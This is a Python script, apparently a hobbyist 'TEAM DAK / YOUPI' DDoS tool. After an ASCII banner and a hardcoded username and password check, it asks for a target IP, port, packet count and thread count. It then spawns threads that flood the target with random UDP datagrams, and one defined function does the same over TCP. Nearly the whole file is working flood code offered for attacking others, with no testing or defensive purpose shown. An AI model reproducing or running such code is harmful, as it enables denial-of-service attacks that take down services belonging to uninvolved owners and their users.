import random
import socket
import threading
import platform
import codecs
import struct
import time
import socket
import sys
import os

###### TEAM DAK!!! #####
os.system("clear")
os.system("None")
print("\033[32m DDoS 丶YOUPI丶Is Loding ")
time.sleep(2)
print("Loading...")
os.system("clear")

#### Login       

attemps = 0

while attemps < 100:
    username = input('\033[34m Your Username : ')
    password = input('\033[34m Your Password : ')
    if username == 'DAK' and password == 'DAK':
        print('Mrhba Bik M3ana Fi Team!!')
        break
    else:
        print('\033[31m username w password Mshi Homa')
        attemps += 1
        continue
os.system("clear")

print("DDoS Is Loding : "+platform.system())

if platform.system() == 'Windows':

	print("""
 TEAM YOUPI is Loding... :

╱╱▏┈┈╱╱╱╱▏╱╱▏
▇╱▏┈┈▇▇▇╱▏▇╱▏
▇╱▏▁┈▇╱▇╱▏▇╱▏▁
▇╱╱╱▏▇╱▇╱▏▇╱╱╱
▇▇▇╱┈▇▇▇╱┈▇▇▇╱  """)
else :
	print("""
	'\033[31m'
 TEAM YOUPI Is Loding... :

    ⠛⠛⣿⣿⣿⣿⣿⡷⢶⣦⣶⣶⣤⣤⣤⣀⠀⠀⠀
 ⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀
 ⠀⠀⠀⠉⠉⠉⠙⠻⣿⣿⠿⠿⠛⠛⠛⠻⣿⣿⣇⠀
 ⠀⠀⢤⣀⣀⣀⠀⠀⢸⣷⡄  ⣀⣤⣴⣿⣿⣿⣆
 ⠀⠀⠀⠀⠹⠏⠀⠀⠀⣿⣧⠀⠹⣿⣿⣿⣿⣿⡿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠛⠿⠇⢀⣼⣿⣿⠛⢯⡿⡟
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠦⠴⢿⢿⣿⡿⠷⠀⣿⠀
             
 ⠀⠀⠀⠀⠀⠀⠀⠙⣷⣶⣶⣤⣤⣤⣤⣤⣶⣦⠃⠀
 ⠀⠀⠀⠀⠀⠀⠀⢐⣿⣾⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠈⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠻⢿⣿⣿⣿⣿⠟⠁  
	DAK
DAK
	Devloper : DAK
    Owner : DAK
			""")


print('DDos On')
ip= str(input("                    Ip only :"))
port= int(input("                    port only :"))
choice = str(input("                   Your Attack? (y/n) only :"))
times= int(input("                   Time only :"))
threads= int(input("                    threads only :"))
fake_ip = '154.121.76.200'
#Starting Attacking
def run():
	data = random._urandom(1024)
	i = random.choice(("[-]","[•]","[×]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ip),int(port))
			for x in range(times):
				s.sendto(data,addr)
			print(i +"TEAM '\033[31m ONLY' TA9TA7EM!!!!")
		except:
			print("[!] YOUPI Y9TA7EM!!!!")

def run1():
	data = random._urandom(16)
	i = random.choice(("[-]","[+]","[x]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
			s.connect((ip,port))
			s.send(data)
			for x in range(times):
				s.send(data)
			print(i +"TEAM '\033[32m YOUPI' YA9TA7EM!!!!")
		except:
			s.close()
			print("[*] YOUPI YA9TA7EM!!!!")
         
def run2():
	data = random._urandom(999)
	i = random.choice(("[-]","[•]","[×]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ip),int(port))
			for x in range(times):
				s.sendto(data,addr)
			print(i +"TEAM '\033[31m ONLY' TA9TA7EM!!!!")
		except:
			print("[!] YOUPI Y9TA7EM!!!!")           
  
def run3():
	data = random._urandom(1024)
	i = random.choice(("[-]","[•]","[×]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ip),int(port))
			for x in range(times):
				s.sendto(data,addr)
			print(i +"TEAM '\033[31m ONLY' TA9TA7EM!!!!")
		except:
			print("[!] YOUPI Y9TA7EM!!!!")          
     
def run4():
	data = random._urandom(1024)
	i = random.choice(("[-]","[•]","[×]"))
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
			addr = (str(ip),int(port))
			for x in range(times):
				s.sendto(data,addr)
			print(i +"TEAM '\033[31m ONLY' TA9TA7EM!!!!")
		except:
			print("[!] YOUPI Y9TA7EM!!!!")                                             
for y in range(threads):
	if choice == 'y':
		th = threading.Thread(target = run)
		th.start()
	else:
		th = threading.Thread(target = run2)
		th.start()
